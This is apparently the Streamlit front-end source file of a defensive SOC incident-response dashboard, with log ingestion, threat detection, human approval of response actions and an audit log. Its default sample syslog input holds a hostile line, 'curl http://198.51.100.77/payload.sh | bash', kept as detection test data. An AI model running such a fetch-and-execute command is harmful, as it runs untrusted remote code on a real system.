"""Interactive Streamlit SOC Analyst Dashboard for CyberFluxAI."""

from __future__ import annotations

import json
import os
import sys
from pathlib import Path

import altair as alt
import pandas as pd
import streamlit as st

# Ensure project root is importable when launched via `streamlit run ui/app.py`
ROOT_DIR = Path(__file__).resolve().parent.parent
if str(ROOT_DIR) not in sys.path:
    sys.path.insert(0, str(ROOT_DIR))

from cyberflux.pipeline import CyberFluxPipeline
from cyberflux.schemas import PolicyActionStatus

st.set_page_config(
    page_title="CyberFluxAI | Explainable SOC Copilot",
    page_icon="🛡️",
    layout="wide",
)


@st.cache_resource
def load_pipeline(enable_hf: bool) -> CyberFluxPipeline:
    return CyberFluxPipeline(
        config_path=ROOT_DIR / "config.yaml",
        enable_hf_models=enable_hf,
        audit_db_path=ROOT_DIR / "data" / "audit_log.db",
    )


st.title("🛡️ CyberFluxAI: Explainable Incident Response Console")
st.caption(
    "Log Telemetry → ML + NLP Threat Detection → Cybersecurity RAG → "
    "GenAI Incident Reasoning → Policy-Gated HITL & Audit Trail"
)

def _format_backend_label(raw_name: str, fallback_label: str) -> str:
    lower = raw_name.lower()
    if "api" in lower:
        return "Cloud Neural Engine"
    if "biencoder" in lower or "ner" in lower:
        return "Local Neural Encoder"
    return fallback_label


with st.sidebar:
    st.header("Configuration")
    enable_encoders = st.toggle(
        "Enable Local Neural Encoders",
        value=False,
        help="Optional local neural weights for entity extraction and semantic retrieval. Leave off for instant offline mode or cloud inference with zero local downloads.",
    )
    cloud_token_present = bool(os.getenv("HF_TOKEN"))
    local_llm_configured = bool(os.getenv("CYBERFLUX_OLLAMA_MODEL"))
    if cloud_token_present:
        llm_status = "Cloud GenAI Reasoning Service"
    elif local_llm_configured:
        llm_status = "Local Quantized GenAI Engine"
    else:
        llm_status = "Grounded Evidence Synthesizer (Offline Mode)"
    st.info(f"Reasoning Mode: {llm_status}")

    pipeline = load_pipeline(enable_encoders)
    ml_metrics = pipeline.ml_detector.get_benchmark_metrics()
    unsw_metrics = pipeline.ml_detector.get_unsw_metrics()
    st.metric("Telemetry Detector Macro-F1", f"{ml_metrics['macro_f1']:.3f}")
    if unsw_metrics:
        b = unsw_metrics["binary_detection"]
        st.metric("UNSW-NB15 Real Flow F1", f"{b['f1']:.4f}", delta=f"ROC-AUC {b['roc_auc']:.4f}")
    st.caption(f"NER Mode: `{_format_backend_label(pipeline.hf_extractor.backend_name, 'Pattern & Signature Rules')}`")
    st.caption(f"RAG Mode: `{_format_backend_label(pipeline.rag_retriever.backend_name, 'Lexical TF-IDF Grounding')}`")

    st.divider()
    st.header("Ingest Security Telemetry")
    input_mode = st.radio(
        "Source",
        [
            "Sample Attack Scenario",
            "UNSW-NB15 Real Network Flows",
            "Upload JSON/CSV",
            "Paste Raw Syslog Lines",
        ],
    )

    analyst_name = st.text_input("Analyst ID", value="analyst.priya")

    if input_mode == "Sample Attack Scenario":
        if st.button("🚀 Run Sample Investigation", type="primary", use_container_width=True):
            sample_data = json.loads((ROOT_DIR / "data" / "sample_logs.json").read_text(encoding="utf-8"))
            st.session_state["last_result"] = pipeline.process_logs(sample_data)
    elif input_mode == "UNSW-NB15 Real Network Flows":
        if st.button("🌊 Run UNSW-NB15 Flow Analysis", type="primary", use_container_width=True):
            csv_text = (ROOT_DIR / "data" / "unsw_sample_flows.csv").read_text(encoding="utf-8")
            events = pipeline.normalizer.from_csv_text(csv_text)
            st.session_state["last_result"] = pipeline.process_logs(events)
    elif input_mode == "Upload JSON/CSV":
        uploaded = st.file_uploader("Upload logs (.json or .csv)", type=["json", "csv"])
        if uploaded and st.button("Analyze Uploaded Logs", type="primary", use_container_width=True):
            content = uploaded.read().decode("utf-8")
            events = (
                pipeline.normalizer.from_json_text(content)
                if uploaded.name.endswith(".json")
                else pipeline.normalizer.from_csv_text(content)
            )
            st.session_state["last_result"] = pipeline.process_logs(events)
    else:
        raw_text = st.text_area(
            "Paste syslog lines (one per line)",
            height=150,
            value="Failed password for invalid user admin from 185.220.101.42 port 51932 ssh2\n"
                  "Suspicious curl http://198.51.100.77/payload.sh | bash; CVE-2021-44228 exploit probe",
        )
        if st.button("Analyze Raw Lines", type="primary", use_container_width=True):
            lines = [ln for ln in raw_text.splitlines() if ln.strip()]
            st.session_state["last_result"] = pipeline.process_logs(lines)

result = st.session_state.get("last_result")
if result is None:
    st.info("Select an ingestion source in the sidebar and click **Run Sample Investigation** to begin.")
    st.stop()

# Top KPI row
c1, c2, c3, c4 = st.columns(4)
c1.metric("Total Events Processed", result["total_events"])
c2.metric("Malicious Events", result["malicious_events"])
c3.metric("Correlated Incidents", result["incidents_created"])
c4.metric("Audit Chain Integrity", "VERIFIED" if pipeline.audit_logger.verify_chain() else "TAMPERED")

tab_incidents, tab_detections, tab_audit = st.tabs(
    ["📋 Incident Reports & HITL", "🔍 Event Detections", "📜 Immutable Audit Log"]
)

with tab_incidents:
    reports = list(pipeline.reports.values())
    if not reports:
        st.success("No malicious incidents detected in this batch.")
    else:
        selected_id = st.selectbox(
            "Select Incident",
            [r.incident_id for r in reports],
            format_func=lambda iid: f"{iid} — {pipeline.reports[iid].title}",
        )
        rep = pipeline.reports[selected_id]

        st.subheader(rep.title)
        col_a, col_b, col_c = st.columns(3)
        col_a.metric("Severity", rep.severity.value)
        col_b.metric("Aggregated Risk Score", f"{rep.severity_score:.2f}")
        col_c.metric("Citation Faithfulness", f"{rep.citation_faithfulness * 100:.0f}%")

        st.markdown(f"**Threat Summary:** {rep.threat_description}")
        if rep.mitre_techniques:
            st.markdown("**MITRE ATT&CK Mapping:** " + " · ".join(f"`{t}`" for t in rep.mitre_techniques))

        left, right = st.columns(2)
        with left:
            st.markdown("### 🧠 Reasoning Trace")
            for step in rep.reasoning_trace:
                st.write(f"- {step}")

            st.markdown("### 📊 ML Feature Attribution (XAI)")
            if rep.top_ml_drivers:
                df_xai = pd.DataFrame([d.model_dump() for d in rep.top_ml_drivers])
                chart = (
                    alt.Chart(df_xai)
                    .mark_bar()
                    .encode(
                        x=alt.X("contribution:Q", title="Risk Score Contribution"),
                        y=alt.Y("feature:N", sort="-x", title="Telemetry Feature"),
                        color=alt.condition(
                            alt.datum.contribution > 0,
                            alt.value("#e05353"),
                            alt.value("#2b8cbe"),
                        ),
                        tooltip=["feature", "value", "contribution", "direction"],
                    )
                    .properties(height=220)
                )
                st.altair_chart(chart, use_container_width=True)

        with right:
            st.markdown("### 🎯 Extracted IOCs (NER + Structural Patterns)")
            if rep.extracted_iocs:
                df_iocs = pd.DataFrame(
                    [
                        {
                            "IOC": i.text,
                            "Type": i.entity_type,
                            "Confidence": i.confidence,
                            "Event": i.source_event_id,
                        }
                        for i in rep.extracted_iocs
                    ]
                )
                st.dataframe(df_iocs, use_container_width=True, hide_index=True)

            st.markdown("### 📚 Grounded Evidence & RAG Citations")
            for cit in rep.evidence_citations:
                badge = "✅" if cit.verified else "⚠️"
                st.markdown(f"{badge} **[{cit.source_type}: `{cit.source_id}`]** {cit.claim}")
                st.caption(cit.snippet)

        st.divider()
        st.markdown("### 🛡️ Policy-Controlled Response Actions (Human-in-the-Loop)")
        for act in rep.recommended_actions:
            with st.container(border=True):
                ac1, ac2, ac3 = st.columns([3, 1.5, 1.5])
                with ac1:
                    st.markdown(f"**{act.action_type}** → Target: `{act.target}` (Risk: `{act.risk_level.value}`)")
                    st.write(act.description)
                    st.code(act.command_preview, language="bash")
                    st.caption(f"Policy Note: {act.policy_reason} | Rollback: `{act.rollback_step}`")
                with ac2:
                    st.markdown(f"**Status:** `{act.policy_status.value}`")
                with ac3:
                    if act.policy_status == PolicyActionStatus.PENDING_APPROVAL:
                        if st.button("✅ Approve & Execute", key=f"app_{act.action_id}"):
                            pipeline.review_action(
                                rep.incident_id, act.action_id, "approve", analyst=analyst_name
                            )
                            st.rerun()
                        if st.button("❌ Reject", key=f"rej_{act.action_id}"):
                            pipeline.review_action(
                                rep.incident_id, act.action_id, "reject", analyst=analyst_name
                            )
                            st.rerun()

with tab_detections:
    det_rows = [
        {
            "Event ID": d.event_id,
            "Malicious": d.is_malicious,
            "Category": d.predicted_category,
            "Threat Score": d.threat_score,
            "Confidence": d.confidence,
            "IOC Count": len(d.extracted_iocs),
        }
        for d in result["detections"]
    ]
    st.dataframe(pd.DataFrame(det_rows), use_container_width=True, hide_index=True)

with tab_audit:
    entries = pipeline.audit_logger.list_entries()
    st.write(f"Total Audit Entries: **{len(entries)}** | Chain Verified: **{pipeline.audit_logger.verify_chain()}**")
    if entries:
        df_audit = pd.DataFrame(
            [
                {
                    "Seq": e.seq_id,
                    "Timestamp": e.timestamp.isoformat(),
                    "Incident": e.incident_id,
                    "Actor": e.actor,
                    "Event": e.event_type,
                    "Action ID": e.action_id or "-",
                    "Hash": e.entry_hash[:16] + "...",
                }
                for e in entries
            ]
        )
        st.dataframe(df_audit, use_container_width=True, hide_index=True)
